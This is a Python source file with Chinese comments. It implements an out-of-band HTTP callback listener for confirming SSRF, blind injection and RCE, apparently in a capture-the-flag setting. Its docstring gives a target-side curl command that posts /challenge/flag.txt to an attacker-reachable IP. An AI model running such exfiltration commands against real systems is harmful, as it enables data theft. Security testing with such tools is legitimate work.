#!/usr/bin/env python3
"""listen —— OOB(带外)HTTP 回调监听器(单文件,零依赖)。

定位:SSRF/盲注/RCE 外联验证。记录每个请求的 IP/方法/路径/请求体到
日志文件(默认同目录 hits.log),响应恒 200 "ok"。GET/POST/HEAD/PUT 都收。

用法:
  python3 listen.py                       # 0.0.0.0:8001,日志 hits.log
  python3 listen.py --port 9001 --log /tmp/hits.log
  python3 listen.py --self-test           # 起服后自打一发验证链路,再退出

自检(--self-test):
  起服 → 自发 GET/POST 各一发 → 校验两条都落日志 → 全绿退出 0。
  任何一步失败非 0 退出。实战教训:监听器低级 bug(client_addr 拼写)
  烧了 3 个轮次才发现——所以先自检再上岗。

目标侧调用示例(容器无外网时打 VPN 内网地址):
  curl -X POST --data-binary @/challenge/flag.txt http://<攻击机可达IP>:8001/exfil
"""
from __future__ import annotations

import argparse
import http.server
import pathlib
import threading

DEFAULT_LOG = pathlib.Path(__file__).resolve().parent / "hits.log"


class Handler(http.server.BaseHTTPRequestHandler):
    log_path: pathlib.Path = DEFAULT_LOG

    def _record(self) -> None:
        n = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(n) if n else b""
        with open(self.log_path, "a", encoding="utf-8") as f:
            f.write(f"{self.client_address[0]} {self.command} {self.path} "
                    f"BODY={body!r}\n")
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Content-Length", "2")
        self.end_headers()
        self.wfile.write(b"ok")

    do_GET = _record
    do_POST = _record
    do_PUT = _record
    do_HEAD = _record

    def log_message(self, *a):  # 静默访问日志(自记 hits.log)
        pass


def self_test(port: int, log: pathlib.Path) -> int:
    import urllib.request

    log.unlink(missing_ok=True)
    # 固定端口被占时自动改用临时端口(实测坑:8001 常被残留监听占住)
    try:
        srv = http.server.HTTPServer(("127.0.0.1", port), Handler)
    except OSError:
        import socket
        s = socket.socket()
        s.bind(("127.0.0.1", 0))
        port = s.getsockname()[1]
        s.close()
        print(f"[self-test] 指定端口被占,改用临时端口 {port}")
        srv = http.server.HTTPServer(("127.0.0.1", port), Handler)
    t = threading.Thread(target=srv.serve_forever, daemon=True)
    t.start()
    try:
        with urllib.request.urlopen(
                f"http://127.0.0.1:{port}/selftest-get", timeout=5) as r:
            assert r.read() == b"ok", "bad response"
        req = urllib.request.Request(f"http://127.0.0.1:{port}/selftest-post",
                                     data=b"payload123", method="POST")
        with urllib.request.urlopen(req, timeout=5) as r:
            assert r.read() == b"ok", "bad response"
        content = log.read_text(encoding="utf-8")
        assert "GET /selftest-get BODY=b''" in content, f"GET missing: {content!r}"
        assert "POST /selftest-post BODY=b'payload123'" in content, \
            f"POST missing: {content!r}"
        print("[self-test] OK: GET+POST recorded with bodies")
        return 0
    except Exception as exc:
        print(f"[self-test] FAIL: {exc}", flush=True)
        return 1
    finally:
        srv.shutdown()


def main() -> int:
    ap = argparse.ArgumentParser(prog="listen", description="OOB 回调监听器")
    ap.add_argument("--host", default="0.0.0.0")
    ap.add_argument("--port", type=int, default=8001)
    ap.add_argument("--log", default=str(DEFAULT_LOG))
    ap.add_argument("--self-test", action="store_true",
                    help="自检模式:起服自打两发验证链路后退出")
    args = ap.parse_args()

    log = pathlib.Path(args.log)
    if args.self_test:
        return self_test(args.port, log)

    Handler.log_path = log
    print(f"[listen] {args.host}:{args.port} -> {log}", flush=True)
    http.server.HTTPServer((args.host, args.port), Handler).serve_forever()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
